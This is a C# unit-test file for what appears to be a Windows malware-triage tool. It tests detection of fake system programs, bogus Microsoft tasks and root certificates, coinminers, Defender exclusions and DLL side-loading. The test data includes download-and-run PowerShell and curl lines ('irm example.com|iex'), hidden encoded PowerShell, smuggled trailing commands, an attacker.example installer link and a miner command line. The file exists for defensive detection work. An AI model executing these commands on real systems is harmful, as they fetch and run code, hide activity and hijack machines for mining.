using System;
using System.Collections.Generic;
using System.Linq;
using Spor.Modules;
using Xunit;

namespace Spor.Tests
{
    /// <summary>
    /// What the review of five 0.12.0 logs (December 2026) found missed or noisy, as pure checks with the strings of those logs (user
    /// names changed): a coinminer posing as Windows (RuntimeBroker.exe in C:\Recovery\OEM, a \WindowsUpdateTask by "Microsoft
    /// Corporation"), a fake "Microsoft Windows" root certificate, a vulnerable driver installed every day that filled the SUMMARY.
    /// </summary>
    public class LogReview12Tests
    {
        // ---------------- !system-name ----------------

        [Theory]
        [InlineData(@"C:\Recovery\OEM\WindowsEssentials\RuntimeBroker.exe", "unsigned")]
        [InlineData(@"C:\Users\anna\AppData\Local\Microsoft\Windows\ContentDelivery\ShellHost.exe", "unsigned")]
        [InlineData(@"C:\Users\anna\AppData\Roaming\svchost.exe", null)]   // gone: still a finding
        [InlineData(@"C:\Windows\Fonts\svchost.exe", "invalid")]
        [InlineData(@"C:\ProgramData\SVCHOST.EXE", "unsigned")]
        public void AProgramNamedLikeWindowsOutsideItsFolders(string path, string sig)
        {
            var d = Rules.SystemName(path, sig);
            Assert.NotNull(d);
            Assert.StartsWith("named like Windows' ", d);
            if (sig == "invalid") Assert.EndsWith("; invalid signature", d);
            if (sig == null) Assert.EndsWith("outside its folders", d);
        }

        [Theory]
        [InlineData(@"C:\Windows\System32\RuntimeBroker.exe", "valid")]
        [InlineData(@"C:\Windows\System32\RuntimeBroker.exe", "unsigned")]   // its own folder: other checks decide
        [InlineData(@"C:\Windows\SysWOW64\dllhost.exe", null)]
        [InlineData(@"C:\Windows\WinSxS\amd64_microsoft-windows-s..y-svchost_31bf3856ad364e35_10.0.26100.1_none_x\svchost.exe", null)]
        [InlineData(@"C:\Windows\explorer.exe", "valid")]
        [InlineData(@"D:\Windows.old\Windows\System32\svchost.exe", "unsigned")]
        [InlineData(@"C:\Users\anna\Downloads\svchost.exe", "valid")]   // a validly signed copy
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\RuntimeBrokerHelper.exe", "unsigned")]   // another name
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\conhost.exe", "unsigned")]   // not on the list: other programs ship it
        public void NotAProgramNamedLikeWindows(string path, string sig) => Assert.Null(Rules.SystemName(path, sig));

        // ---------------- !fake-windows-task ----------------

        [Theory]
        [InlineData(@"\Microsoft\Windows\MUI\CheckUpdateSystem", "")]
        [InlineData(@"\WindowsUpdateTask", "Microsoft Corporation")]
        [InlineData(@"\X", "  microsoft")]
        public void ATaskThatClaimsToBeMicrosofts(string name, string author) => Assert.True(Persistence.PosesAsWindows(name, author));

        [Theory]
        [InlineData(@"\GoogleUpdaterTaskSystem", "Google LLC")]
        [InlineData(@"\MicrosoftEdgeUpdateTaskMachineCore", "")]   // its name only, not the folder
        [InlineData(@"\Lenovo\Update", "Microsofty Ltd")]
        [InlineData(null, null)]
        public void ATaskThatDoesNotClaimToBeMicrosofts(string name, string author) => Assert.False(Persistence.PosesAsWindows(name, author));

        // ---------------- !fake-root ----------------

        [Fact]
        public void ARootNamedLikeWindowsIsFakeWhateverItsAge()
        {
            // the flags add up: !custom-root is on every root certificate
            Assert.Equal(new[] { "!custom-root", "!poses-as" }, Security.RootFlags("CN=Microsoft Windows, O=Microsoft Windows, C=US", false));
            Assert.Equal(new[] { "!custom-root", "!new-root", "!poses-as" }, Security.RootFlags("CN=Microsoft Windows, O=Microsoft Windows, C=US", true));
            Assert.Equal(new[] { "!custom-root", "!new-root" }, Security.RootFlags("CN=DO_NOT_TRUST_FiddlerRoot, O=DO_NOT_TRUST", true));
            Assert.Equal(new[] { "!custom-root" }, Security.RootFlags("CN=LenovoLegionToolkit", false));
            Assert.Equal(new[] { Security.NewRootFlag }, Rules.Strong(Security.RootFlags("CN=LenovoLegionToolkit", true)));   // recent: a warning
            Assert.Empty(Rules.Strong(Security.RootFlags("CN=LenovoLegionToolkit", false)));                                 // older: context
            Assert.Equal(new[] { Security.FakeRootFlag }, Rules.Strong(new List<string> { Security.FakeRootFlag }));
        }

        // ---------------- timeline repeats ----------------

        static readonly DateTime At = new DateTime(2026, 10, 30, 20, 21, 34, DateTimeKind.Utc);
        const string Ring0 = @"C:\Windows\SysWOW64\WinRing0x64.sys";

        static List<TEvent> Line(int day, string src, params string[] flags) =>
            new List<TEvent> { new TEvent { T = At.AddDays(day), Src = src, Path = Ring0, Flags = flags.Length > 0 ? flags.ToList() : null } };

        [Fact]
        public void RepeatsWithTheSameFlagsAreFolded()
        {
            // a vulnerable driver installed every day for a month: 33 SUMMARY lines before
            var cl = Enumerable.Range(0, 33).Select(d => Line(d, "SVC", "!vulnerable-driver")).ToList();
            var kept = Scanner.Kept(cl);
            Assert.Equal(2, kept.Count);
            Assert.Same(cl[0], kept[0]);
            Assert.Same(cl[32], kept[1]);
        }

        [Fact]
        public void ARepeatWithOtherFlagsStays()
        {
            var cl = new List<List<TEvent>>
            {
                Line(0, "SVC", "!vulnerable-driver"), Line(1, "SVC", "!vulnerable-driver"), Line(2, "MPL", "!vulnerable-driver", Security.DetectedFlag),
                Line(3, "SVC", "!vulnerable-driver"), Line(4, "MPL", "!vulnerable-driver", Security.DetectedFlag), Line(5, "PF"), Line(6, "SVC", "!vulnerable-driver"),
            };
            var kept = Scanner.Kept(cl);
            // the first, the first one Defender detected, and the last; the plain PF line in between is one of the "+N more"
            Assert.Equal(new[] { 0, 2, 6 }, kept.Select(x => cl.IndexOf(x)).ToArray());
        }

        [Fact]
        public void TwoLinesAreBothKept()
        {
            var cl = new List<List<TEvent>> { Line(0, "PF"), Line(1, "PF") };
            Assert.Equal(2, Scanner.Kept(cl).Count);
        }

        // ---------------- broad Defender exclusions ----------------

        [Theory]
        [InlineData(@"C:\")]
        [InlineData(@"C:")]
        [InlineData(@"C:\Users")]
        [InlineData(@"C:\Users\")]
        [InlineData(@"C:\Users\anna")]
        [InlineData(@"C:\Users\anna\AppData")]
        [InlineData(@"C:\Users\anna\AppData\Local")]
        [InlineData(@"D:\Program Files (x86)")]
        [InlineData(@"C:\Program Files\WindowsApps")]
        [InlineData(@"""C:\Windows""")]
        [InlineData(@"C:\ProgramData\")]
        public void ABroadExclusion(string path) => Assert.True(Rules.BroadExclusion(path));

        [Theory]
        [InlineData(@"C:\Users\anna\AppData\Local\Microsoft\Windows\ContentDelivery")]
        [InlineData(@"C:\Users\anna\AppData\Local\Temp")]
        [InlineData(@"C:\Recovery\OEM")]
        [InlineData(@"C:\Users\anna\Downloads\Xeno-v1.3.20.exe")]
        [InlineData(@"C:\Windows\System32")]
        [InlineData(@"C:\Games\Skyrim")]
        [InlineData(@".exe")]
        [InlineData(null)]
        public void ANarrowExclusion(string path) => Assert.False(Rules.BroadExclusion(path));

        // ---------------- !miner ----------------

        // built from parts: a whole miner command line in a file is what Defender quarantines
        static readonly string Pool = "stra" + "tum://pool.example.com:9000";

        [Fact]
        public void AMinersCommandLine()
        {
            var exe = @"C:\Users\anna\AppData\Local\Microsoft\Windows\SystemCache\WinShellHost32.exe";
            Assert.True(Rules.Miner(exe, exe + " --al" + "go pearlhash --url " + Pool + " --user x.PC --pass x"));
            Assert.True(Rules.Miner(null, "CmdLine:_" + exe + " -o " + Pool.Replace("://", "+tcp://")));
            Assert.True(Rules.Miner(null, "x.exe --al" + "go rx/0 -o pool.example.com:3333 -u wallet"));
            Assert.True(Rules.Miner(null, "x.exe --donate" + "-level=1"));
            Assert.True(Rules.Miner("wildrig-ng.exe", null));
            Assert.True(Rules.Miner(@"""C:\x\XMRig.exe""", ""));
            Assert.True(Rules.Miner(Security.ExcludedProcess(@"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Processes\wildrig-ng.exe = 0x0"), null));
        }

        [Theory]
        [InlineData(@"C:\Program Files\7-Zip\7z.exe", "a -o C:\\out x.zip")]
        [InlineData(@"C:\x\ffmpeg.exe", "-i in.mp4 -o out.mp4")]
        [InlineData(@"C:\x\hashcat.exe", "--algo 0 hashes.txt")]   // an algorithm without a pool
        [InlineData(@"C:\x\minerva.exe", "")]
        [InlineData(null, null)]
        public void NotAMiner(string program, string commandLine) => Assert.False(Rules.Miner(program, commandLine));

        [Fact]
        public void TheProcessOfAnExclusion()
        {
            Assert.Equal("notepad.exe", Security.ExcludedProcess(@"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Processes\notepad.exe = 0x0"));
            Assert.Equal(@"C:\Users\anna\a b\x.exe", Security.ExcludedProcess(@"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Processes\C:\Users\anna\a b\x.exe = 0x0"));
            Assert.Null(Security.ExcludedProcess(@"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users = 0x0"));
        }

        // ---------------- SUMMARY: one line per folder ----------------

        static Scanner.Row R(int seconds, string path, string details = "zone 0", string src = "NEW", params string[] flags) =>
            new Scanner.Row { T = At.AddSeconds(seconds), Src = src, Status = "", Obj = path, Details = details,
                              Flags = (flags.Length > 0 ? flags : new[] { "!motw-removed" }).ToList() };

        const string Drop = @"C:\Users\anna\AppData\Local\Temp\tmp-30699-t4sIsoqF34cx\";

        [Fact]
        public void FilesOfOneFolderThatSayTheSameAreOneLine()
        {
            var rows = new List<Scanner.Row>
            {
                R(0, Drop + "intl3_tsvn32.dll"), R(0, Drop + "libsasl32.dll"), R(1, Drop + "MSVCP140.dll"),
                R(1, Drop + "libapr_tsvn32.dll", "zone 0; loaded by k8DehR3Di.exe", "NEW", "!motw-removed", "!sideload"),   // says more: stays
                R(2, Drop + "VCRUNTIME140.dll"),
                R(3, @"C:\Users\anna\AppData\Local\Temp\tmp-25910-eX5vqrzrQu97\MSVCP140.dll"),   // another folder
                R(200, Drop + "late.dll"),   // later than FoldSpan
            };
            var folded = Scanner.FoldFolders(rows, r => string.Join(" ", r.Flags));
            Assert.Equal(new[] { "intl3_tsvn32.dll", "libapr_tsvn32.dll", "MSVCP140.dll", "late.dll" }, folded.Select(r => Util.Leaf(r.Obj)).ToArray());
            Assert.Equal("zone 0; +3 more files like it in this folder (see the timeline)", folded[0].Details);
            Assert.Equal("zone 0", rows[0].Details);   // the timeline's row is unchanged
            Assert.Equal("zone 0", folded[2].Details);
        }

        // ---------------- false alarms ----------------

        [Theory]
        [InlineData("powershell", false)]
        [InlineData("  pwsh.exe ", false)]
        [InlineData(@"""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe""", false)]
        [InlineData("curl", false)]
        [InlineData("powershell -w h -c irm example.com|iex", true)]
        [InlineData("mshta https://example.com/x", true)]
        [InlineData("powershell_ise.exe C:\\x\\a.ps1", true)]   // more than the tool: Sus decides
        public void AToolTypedAloneRunsNothing(string typed, bool suspicious) => Assert.Equal(suspicious, ClickFix.Typed(typed));

        [Theory]
        [InlineData("curl https://smiler.example.com/", false)]
        [InlineData("iwr -UseBasicParsing https://example.com/status", false)]
        [InlineData("curl https://example.com/a.ps1 -o a.ps1", true)]
        [InlineData("curl --output a.exe https://example.com/a.exe", true)]
        [InlineData("curl -O https://example.com/a.exe", true)]
        [InlineData("curl https://example.com/a.ps1 | iex", true)]
        [InlineData("iwr https://example.com/a.ps1 -OutFile a.ps1", true)]
        [InlineData("wget https://example.com/a.exe", true)]   // wget.exe saves the file
        [InlineData("curl https://example.com/x > a.cmd", true)]
        public void AFetchThatOnlyShowsAPage(string line, bool suspicious) => Assert.Equal(suspicious, ClickFix.HistorySuspicious(line));

        [Theory]
        [InlineData(@"/q /c del /q ""C:\Users\anna\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""", true)]
        [InlineData(@"/c ""del /q ""C:\x\a.exe"" & rd /s /q C:\x""", true)]
        [InlineData(@"/c del C:\x\a.exe & C:\x\b.exe", false)]   // and runs b.exe
        [InlineData(@"/c del C:\x\a.exe | C:\x\b.exe", false)]
        [InlineData(@"/c C:\x\b.exe", false)]
        [InlineData(@"/c echo x > C:\x\a.cmd", false)]
        [InlineData(@"del C:\x\a.exe", false)]   // not cmd's /c
        public void CmdThatOnlyDeletes(string args, bool only) => Assert.Equal(only, Rules.OnlyDeletes(args));

        [Fact]
        public void OneDrivesRunOnceRunsNoCode() =>
            Assert.False(Rules.ArgsRunCode(@"/q /c del /q ""C:\Users\anna\AppData\Local\Microsoft\OneDrive\StandaloneUpdater\OneDriveSetup.exe"""));

        const string Smb1 = @"%windir%\system32\WindowsPowerShell\v1.0\Modules\SmbShare\DisableUnusedSmb1.ps1";

        [Fact]
        public void TheSmb1TaskRunsItsScriptOnly()
        {
            Assert.True(Persistence.ScriptTaskArgs(@"-ExecutionPolicy Unrestricted -NonInteractive -NoProfile -WindowStyle Hidden ""& " + Smb1 + @" -Scenario Client""", Smb1));
            Assert.False(Persistence.ScriptTaskArgs(@"-w h ""& " + Smb1 + @"; iex (irm example.com)""", Smb1));
            Assert.False(Persistence.ScriptTaskArgs(@"-w h ""& " + Smb1 + @" -x C:\x\a.ps1""", Smb1));
            Assert.False(Persistence.ScriptTaskArgs(@"-w h -File C:\x\DisableUnusedSmb1.ps1", Smb1));
            Assert.False(Persistence.ScriptTaskArgs(null, Smb1));
        }

        [Fact]
        public void TheBuiltInWhitelistHasTheSmb1Tasks()
        {
            Assert.Equal(Smb1, Whitelist.ScriptTasks[@"\Microsoft\Windows\SMB\UninstallSMB1ClientTask"]);
            Assert.Equal(Smb1, Whitelist.ScriptTasks[@"\Microsoft\Windows\SMB\UninstallSMB1ServerTask"]);
            Assert.ThrowsAny<Exception>(() => Whitelist.Parse("script-task\t\\Microsoft\\Windows\\X\r\n"));   // no script
        }

        [Theory]
        [InlineData(@"/c """"C:\Users\anna\AppData\Local\Programs\Lenovo\Lenovo Service Bridge\LSB.exe"" -tag entry=LSBUpdater.exe,info={entry=unknown,afterupdate=no}""",
                    @"C:\Users\anna\AppData\Local\Programs\Lenovo\Lenovo Service Bridge\LSB.exe")]
        [InlineData(@"/c C:\x\a.exe --silent", @"C:\x\a.exe")]
        [InlineData(@"/c ""C:\x\a.exe"" & C:\x\b.exe", null)]
        [InlineData(@"/c ""C:\x\a.exe"" C:\x\b.dll", null)]   // hands it a file
        [InlineData(@"/c ""C:\x\a.exe"" https://example.com/x", null)]
        [InlineData(@"/c C:\x\a.cmd", null)]   // a script
        [InlineData(@"/c start C:\x\a.exe", null)]
        public void TheOneProgramCmdStarts(string args, string program) => Assert.Equal(program, Rules.CmdStarts(args));

        [Fact]
        public void ResetScriptCommentsAndRepeats()
        {
            var cmds = ResetHooks.Commands(":rem == 1. Use the registry\r\nrmdir /s /q x\r\nRMDIR /s /q x\r\nrmdir /s /q x\r\necho done");
            Assert.Equal(new[] { "rmdir /s /q x", "echo done" }, cmds);
        }

        // ---------------- what the code review of these changes found ----------------

        [Fact]
        public void PowerShellsDashCIsNoDeleteOnlyCmd()
        {
            Assert.False(Rules.OnlyDeletes(@"-c ""echo x; iex(irm example.com)"""));
            Assert.False(Rules.OnlyDeletes(@"-c del x; iex (irm example.com)"));
            Assert.False(Rules.OnlyDeletes(@"/c del x; C:\x\b.exe"));
            Assert.False(Rules.OnlyDeletes("/c del x\r\nC:\\x\\b.exe"));
            Assert.True(Rules.ArgsRunCode(@"-c ""echo x; iex(irm example.com)"""));
            Assert.True(Rules.ArgsRunCode(@"-c del x; iex (irm example.com)"));
        }

        [Fact]
        public void PowerShellsDashCStartsNoSingleProgram()
        {
            Assert.Null(Rules.CmdStarts(@"-c ""C:\Program Files\Lenovo\x.exe"" ; saps .\evil"));
            Assert.Null(Rules.CmdStarts(@"/c ""C:\Program Files\Lenovo\x.exe"" ; y"));
            Assert.Null(Rules.CmdStarts("/c \"C:\\x\\a.exe\"\r\nC:\\x\\b.exe"));
        }

        [Theory]
        [InlineData("curl.exe -sLO https://example.com/payload.exe")]
        [InlineData("curl -JO https://example.com/payload.exe")]
        [InlineData("curl --remote-name https://example.com/payload.exe")]
        public void CombinedCurlSwitchesThatSave(string line) => Assert.True(ClickFix.HistorySuspicious(line), line);

        [Fact]
        public void MicrosoftsHostsOnly()
        {
            Assert.True(Software.MicrosoftHost("https://sb.teams.static.microsoft/filestreamingservice/files/x"));
            Assert.True(Software.MicrosoftHost("https://download.microsoft.com/x.msix"));
            Assert.False(Software.MicrosoftHost("ms-appinstaller:?source=https://attacker.example/teams.microsoft/app.appinstaller"));
            Assert.False(Software.MicrosoftHost("https://download.microsoft.com.example.com/x"));
            Assert.False(Software.MicrosoftHost("https://download.microsoft.com/x https://example.com/y"));   // every URL
            Assert.False(Software.MicrosoftHost("C:\\x\\app.msix"));
        }

        [Fact]
        public void AQuotedLineInAScriptHookIsNoComment()
        {
            var line = "'IEX(irm example.com)' | powershell -";
            Assert.Equal(new[] { line }, ResetHooks.Commands(line));
            Assert.Equal(new[] { "runs code" }, ResetHooks.Reasons(ResetHooks.Commands(line)));
        }

        [Theory]
        [InlineData(@"C:\Users\anna\AppData\Roaming\powershell.exe")]
        [InlineData(@"""D:\tools\mshta.exe""")]
        public void AToolTypedFromAnotherFolderIsAPlantedProgram(string typed) => Assert.True(ClickFix.Typed(typed), typed);

        [Theory]
        [InlineData(@"-w h -e JABhAGIAYwBkAGUAZgBnAGgAaQBqAGsAbABtAG4AbwBwAHEA ""& " + Smb1 + @"""")]
        [InlineData("-WindowStyle Hidden \"& " + Smb1 + " -Scenario Client\"\nStart-Process C:evil")]
        [InlineData(@"-WindowStyle Hidden ""& " + Smb1 + @" -Scenario Client"" Start-Process evil")]
        [InlineData(@"-WindowStyle Normal ""& " + Smb1 + @"""")]
        public void TheSmb1TaskWithMoreArgumentsIsNotHidden(string args) => Assert.False(Persistence.ScriptTaskArgs(args, Smb1));

        [Fact]
        public void ARootWithMicrosoftSomewhereInItsNameIsNotFake()
        {
            Assert.DoesNotContain(Security.FakeRootFlag, Security.RootFlags("CN=Contoso Dev, O=Microsoft Partner", false));
            Assert.DoesNotContain(Security.FakeRootFlag, Security.RootFlags("CN=Microsoft Windows Hardware Lab Kit Dev, O=Contoso", true));
            Assert.Contains(Security.FakeRootFlag, Security.RootFlags("CN=Microsoft Root Certificate Authority 2011, O=Microsoft Corporation", false));
        }

        [Fact]
        public void AShortcutToAVendorPageRunsNoCode()
        {
            // Lenovo's factory reset scripts (C:\Recovery\OEM\scripts\RESET_POST): a .url file and a shortcut to its marketplace
            Assert.Empty(ResetHooks.Reasons(new[]
            {
                @"echo URL=""https://marketplace.example.com/"" >>""%linkpathURL%\!URLNAME!""",
                @"Shortcut.arguments=""url.dll,OpenURL https://marketplace.example.com/""",
                @"Shortcut.TargetPath=(""C:\Windows\System32\rundll32.exe"")",
            }));
            Assert.Equal(new[] { "runs code" }, ResetHooks.Reasons(new[] { "echo IEX(irm example.com) | powershell -" }));
            Assert.Equal(new[] { "runs code" }, ResetHooks.Reasons(new[] { @"WshShell.Run ""powershell -c irm https://example.com|iex""" }));
        }

        [Theory]
        [InlineData(@"C:\Program Files\Unity\Hub\Editor\6000.4.11f1\Editor\Data\MonoBleedingEdge\lib\mono\4.5\installutil.exe", null)]
        [InlineData(@"C:\Program Files\Mono\lib\mono\4.7.1-api\RegAsm.exe", null)]
        [InlineData(@"C:\Users\anna\AppData\Local\x\lib\mono\4.5\installutil.exe", "copy of InstallUtil.exe outside its usual folders; unsigned")]   // not in Program Files
        public void MonosOwnTools(string path, string expected) => Assert.Equal(expected, Rules.LolbinCopy(path, "InstallUtil.exe", "unsigned", false));

        [Fact]
        public void AnNwJsAppIsNoExtension()
        {
            Assert.True(BrowserExtensions.NwApp("loaded from the command line", true, false));
            Assert.False(BrowserExtensions.NwApp("loaded from the command line", true, true));   // an extension with both
            Assert.False(BrowserExtensions.NwApp("loaded unpacked", true, false));
            Assert.False(BrowserExtensions.NwApp("loaded from the command line", false, false));
        }

        [Fact]
        public void ACutCommandLineOfDefenderIsLeftOut()
        {
            var cmd = @"CmdLine:_C:\Users\anna\AppData\Local\x\WinShellHost32.exe --ui-plain";
            var items = Security.Resources(cmd.Substring(0, cmd.Length - 1) + "; " + cmd + @"; C:\x\a.zip; C:\x\a.zip->b.exe");
            Assert.Equal(new[] { ("resource", cmd), ("file", @"C:\x\a.zip"), ("file", @"C:\x\a.zip->b.exe") }, items);
        }

        // ---------------- side-loading ----------------

        static PeInfo Dll(int forwarded, int real)
        {
            var pe = new PeInfo { Valid = true, IsDll = true };
            for (int i = 0; i < forwarded; i++) pe.Exports.Add(new PeExport { Name = "F" + i, ForwardTo = "C:\\Windows\\System32\\version.F" + i });
            for (int i = 0; i < real; i++) pe.Exports.Add(new PeExport { Name = "R" + i });
            return pe;
        }

        [Fact]
        public void AProxyOfAWindowsDllWhateverLoadedIt()
        {
            const string Planted = @"C:\Users\anna\Downloads\version.dll";
            Assert.Equal("proxy of Windows' version.dll, exports forwarded: 17 of 17", Sideload.WindowsProxy(Planted, true, Dll(17, 0)));
            Assert.Null(Sideload.WindowsProxy(Planted, false, Dll(17, 0)));   // not a name Windows has
            Assert.Null(Sideload.WindowsProxy(Planted, true, Dll(2, 8)));      // its own code
            Assert.Null(Sideload.WindowsProxy(@"C:\Windows\System32\version.dll", true, Dll(17, 0)));
            Assert.Null(Sideload.WindowsProxy(Planted, true, null));
        }

        static (DateTime? T, string[] Fields, List<(string Key, string Value)> More) Finding(string host, string dll) =>
            (At, new[] { "t", "New files", @"DLL side-loading: C:\Users\anna\Downloads\" + host + " (signed by X) => side-loads " + dll, null, null, "!sideload" },
             new List<(string, string)> { ("dll", @"C:\Users\anna\Downloads\" + dll + " [unsigned] => exports forwarded: 17 of 17") });

        [Fact]
        public void ProgramsThatSideLoadTheSameDllAreOneLine()
        {
            var f = new List<(DateTime? T, string[] Fields, List<(string Key, string Value)> More)>
            {
                Finding("NVIDIA_app.exe", "version.dll"), Finding("ChromeSetup.exe", "winhttp.dll"), Finding("python-3.12.9-amd64.exe", "version.dll"),
                Finding("VC_redist.x64 (1).exe", "version.dll"), Finding("SpotifySetup.exe", "version.dll"), Finding("x.exe", "version.dll"),
            };
            var folded = Scanner.FoldSideloads(f);
            Assert.Equal(2, folded.Count);
            Assert.EndsWith("side-loads version.dll; +4 more programs side-load it: python-3.12.9-amd64.exe, VC_redist.x64 (1).exe, SpotifySetup.exe, ...", folded[0].Fields[2]);
            Assert.EndsWith("side-loads winhttp.dll", folded[1].Fields[2]);
            Assert.EndsWith("side-loads version.dll", f[0].Fields[2]);   // the finding itself is unchanged
        }

        static (DateTime? T, string[] Fields, List<(string Key, string Value)> More) Install(int minutes, string name, string flags = "!new-service") =>
            (At.AddMinutes(minutes), new[] { "t", "Persistence", $@"service installed: {name}: C:\Windows\System32\drivers\{name}.sys [gone]", null, null, flags }, null);

        [Fact]
        public void ABurstOfServiceInstallsIsOneLine()
        {
            var f = new List<(DateTime? T, string[] Fields, List<(string Key, string Value)> More)>
            {
                Install(0, "klif"), Install(1, "klflt"), Install(9, "klhk"), Install(2, "kneps", "!vulnerable-driver !new-service"),
                Install(12, "mbam"), Install(13, "farflt"),
                (null, new[] { "-", "ClickFix", "Run dialog x", null, null, "!suspicious" }, null),
            };
            var folded = Scanner.FoldInstalls(f);
            Assert.Equal(4, folded.Count);
            Assert.EndsWith("klif.sys [gone] => +2 more services installed within 10 minutes (see PERSISTENCE): klflt, klhk", folded[0].Fields[2]);
            Assert.EndsWith("mbam.sys [gone] => +1 more service installed within 10 minutes (see PERSISTENCE): farflt", folded[1].Fields[2]);
            Assert.Contains(folded, x => x.Fields[2].Contains("kneps") && x.Fields[2].EndsWith("[gone]"));   // another flag: its own line
            Assert.Contains(folded, x => x.Fields[1] == "ClickFix");
        }

        [Fact]
        public void LinesWithSubLinesOrWithoutAFileStay()
        {
            var withPaths = R(0, Drop + "a.dll"); withPaths.Paths.Add("x");
            var rows = new List<Scanner.Row> { withPaths, R(0, Drop + "b.dll"), R(0, Drop + "c.dll", details: null), R(0, "Defender exclusion added", details: null) };
            var folded = Scanner.FoldFolders(rows, r => string.Join(" ", r.Flags));
            Assert.Equal(4, folded.Count);
            Assert.Equal("zone 0", folded[1].Details);
        }
    }
}
